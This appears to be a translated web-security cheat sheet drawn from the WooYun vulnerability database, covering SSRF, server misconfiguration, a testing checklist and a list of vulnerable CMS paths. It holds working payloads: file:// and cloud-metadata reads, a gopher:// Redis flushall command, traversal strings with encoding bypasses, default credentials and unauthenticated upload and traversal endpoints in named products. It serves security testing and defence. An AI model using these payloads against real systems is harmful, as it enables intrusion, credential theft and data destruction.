# Web Security – SSRF, Server Configuration Errors, Comprehensive Checklist

> Source: WooYun Vulnerability Database | Extracted from web-file-infra.md (SSRF + configuration error + checklist + CMS/URL appendix)

## IV. SSRF and Protocol Exploitation

### 4.1 Nature of the Vulnerability

```
The essence of SSRF: The server initiates the request on behalf of the user, and the attacker controls the target of the request.
Risk: Internal network scanning → Access to internal services → File reading → Command execution
```

### 4.2 Common Triggers

- The URL parameter in the file download function
- Image loading/proxy functionality
- Web page preview/screenshot feature
- URL Import Feature
- Webhook/Callback Configuration

### 4.3 Agreement Utilization

```bash
# file:// -arbitrary file reading
file:///etc/passwd
file:///C:/windows/win.ini

# dict:// -port scanning/service interaction
dict://127.0.0.1:6379/info     # Redis
dict://127.0.0.1:11211/stats   # Memcached

# gopher:// -Construct an arbitrary TCP request
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall

# http:// -Internal network probing
http://127.0.0.1:8080
http://169.254.169.254/latest/meta-data/  # Cloud metadata
```

### 4.4 Bypass Techniques

```bash
# IP address obfuscation to bypass detection
127.0.0.1 -> 0x7f000001 -> 2130706433 -> 017700000001 -> 127.1
# DNS re-binding: resolve to an external IP address, then quickly switch to 127.0.0.1.
# Short link/302 redirect: Redirects via an external URL to an internal network address.
```

### 4.5 Defensive Measures

1. Whitelist restrictions: Restrict requests based on the target domain name/IP address.
2. Protocol restrictions: Only HTTP/HTTPS are permitted.
3. Internal network isolation: Requests to RFC 1918 addresses and to 127.0.0.1 are prohibited.
4. DNS resolution verification: After resolution, verify again the IP address origin.
5. Disable redirection: or limit the number of redirects and re-validate.

---

## V. Server Configuration Error

### 5.1 Analyzing Configuration Errors

| Issue | Risk | Inspection Method |
|-----|------|---------|
| IIS 6.0 parsing vulnerability remains unpatched | `shell.asp;.jpg` executable | Test by uploading a file with a semicolon in its filename |
| Nginx cgi.fix_pathinfo=1 | `/img.jpg/.php` parsed as PHP | Upload images to access `/img.jpg/x.php` |
| Apache multi-suffix parsing | `shell.php.xxx` parsed | Test uploading files with double extensions |
| Upload executable scripts to the directory | Execute the webshell directly | Upload script files for testing |
| Expand directory listing | Reveal all files | View directory URL |

### 5.2 Permission Configuration Error

| Issue | Risk | Fix |
|-----|------|------|
| Web process runs with high privileges | Directly obtains root privileges after privilege escalation | Runs as a low-privilege user |
| Upload directory with 777 permissions | Arbitrary write + execute | Set permissions to 644/755 |
| Configuration file readable | Credential leakage | Move out of the web directory and restrict permissions |
| No IP restrictions on the management backend | Accessible via the public network | IP whitelist/VPN |

### 5.3 Default Configuration Risks

```bash
# Default administrative backend path
/admin/ | /manager/ | /console/ | /system/
/phpmyadmin/ | /adminer.php

# Default credentials (high-frequency)
admin/admin | admin/123456 | admin/admin123
root/root | test/test

# Default debugging port
8080 (Tomcat) | 9090 (manage) | 3306 (MySQLouter net)
6379 (RedisNo password required) | 27017 (MongoDBNot certified)
```

### 5.4 Spring Boot Actuator Leak

```bash
/actuator/env          # Environment variables (including passwords)
/actuator/configprops  # Configuration properties
/actuator/heapdump     # Heap memory dump (containing sensitive data)
/actuator/mappings     # All URL mappings
```

---

## VI. Comprehensive Practical Checklist

### 6.1 File Upload Testing

- [] Scan common editor paths (FCKeditor/eWebEditor/UEditor)
- [] Disable JavaScript testing for front-end validation
- [] Test extension bypass techniques: case variation, double-character repetition, special suffixes,%00 truncation, and semicolon-based truncation
- [] Modify the Content-Type to image/jpeg
- [] Add the GIF89a file header / Create a GIF image
- [] Identify the server type and test the corresponding DNS resolution vulnerability.
- [] Testing. htaccess/.user.ini upload hijacking and parsing exploitation.
- [] Analyze the file naming conventions and test path traversal attacks.
- [] Test upload under competitive conditions

### 6.2 File Traversal Testing

- [] Identify file-related parameters (filename/path/file/url/download)
- [] Basic traversal: `../../../../../etc/passwd`
- [] Windows testing: `..\..\..\..\..\windows\win.ini`
- [ ] Java Web: `../WEB-INF/web.xml`
- [] URL encoding bypass: `%2e%2e%2f` / double encoding `%252e%252e%252f`
- [] Unicode bypass: `%c0%ae%c0%ae/`
- [] Empty-byte truncation: `../etc/passwd%00.jpg`
- [] Absolute path: `/etc/passwd` / `file:///etc/passwd`

### 6.3 Information Leakage Scanning

- [] Version control: `/.git/config` `/.svn/entries` `/.svn/wc.db`
- [] Backup files: `/wwwroot.rar` `/www.zip` `/backup.sql` `/{domain}.zip`
- [] Configuration backup: `/config.php.bak` `/web.config.bak` `/.env.bak`
- [] Environmental files: `/.env` `/.env.production`
- [] Probe files: `/phpinfo.php` `/info.php` `/test.php`
- [] Log files: `/ctp.log` `/debug.log` `/storage/logs/`
- [] Management interface: `/phpmyadmin/` `/adminer.php` `/swagger-ui.html`
- [ ] Spring Boot: `/actuator/env` `/actuator/heapdump`
- [] Google Hacking syntax-assisted search

### 6.4 SSRF Testing

- [] Identify URL/proxy/callback parameters
- [] Test file:///etc/passwd protocol read access
- [] Test internal network address: http://127.0.0.1:port
- [] Cloud metadata: `169.254.169.254`
- [] IP address transformation bypass: hexadecimal/decimal/abbreviated notation
- [] Bypassing DNS rebinding/302 redirects

---

## Appendix A: Quick Reference Guide to High-Risk CMS Vulnerabilities

| CMS/System | Vulnerability Type | Path | Conditions |
|---------|---------|------|------|
| Wanhu OA ezOffice | Arbitrary Upload | `/defaultroot/dragpage/upload.jsp` |%00 String Truncation |
| Yonyou Collaboration Platform | Upload Any File | `/oaerp/ui/sync/excelUpload.jsp` | Bypass JS + Exploit Filename |
| Kingdee GSiS | Upload Any File | `/kdgs/core/upload/upload.jsp` | Registered Users |
| Jinzhi Education epstar | File traversal | `/epstar/servlet/RaqFileServer?action=open&fileName=/../WEB-INF/web.xml` | No authentication required |
| Zhiyuan OA | Log leakage | `/ctp.log` | Direct access |


## Appendix C: General Vulnerability URL Patterns

```bash
# PHP File Traversal
/down.php?filename=../../../etc/passwd
/pic.php?url=[base64Encoding path]

# Iterating through JSP files
/download.jsp?path=../WEB-INF/web.xml
/servlet/RaqFileServer?action=open&fileName=/../WEB-INF/web.xml

# ASP/ASPX file traversal
/DownLoad.aspx?Accessory=../web.config
/download.ashx?file=../../../web.config

# Resinspecific
/resin-doc/resource/tutorial/jndi-appconfig/test?inputFile=/etc/passwd
```

---

>**Supply chain/cloud deployment/framework CVE**→ Migrated to [web-deployment-security.md] (web-deployment-security.md)
>**CORS/GraphQL/HTTP smuggling/WebSocket/OAuth**→ Migrated to [web-modern-protocols.md](web-modern-protocols.md)

* Extracted from the WooYun vulnerability database (88,636 entries) | For security research and defensive reference only*
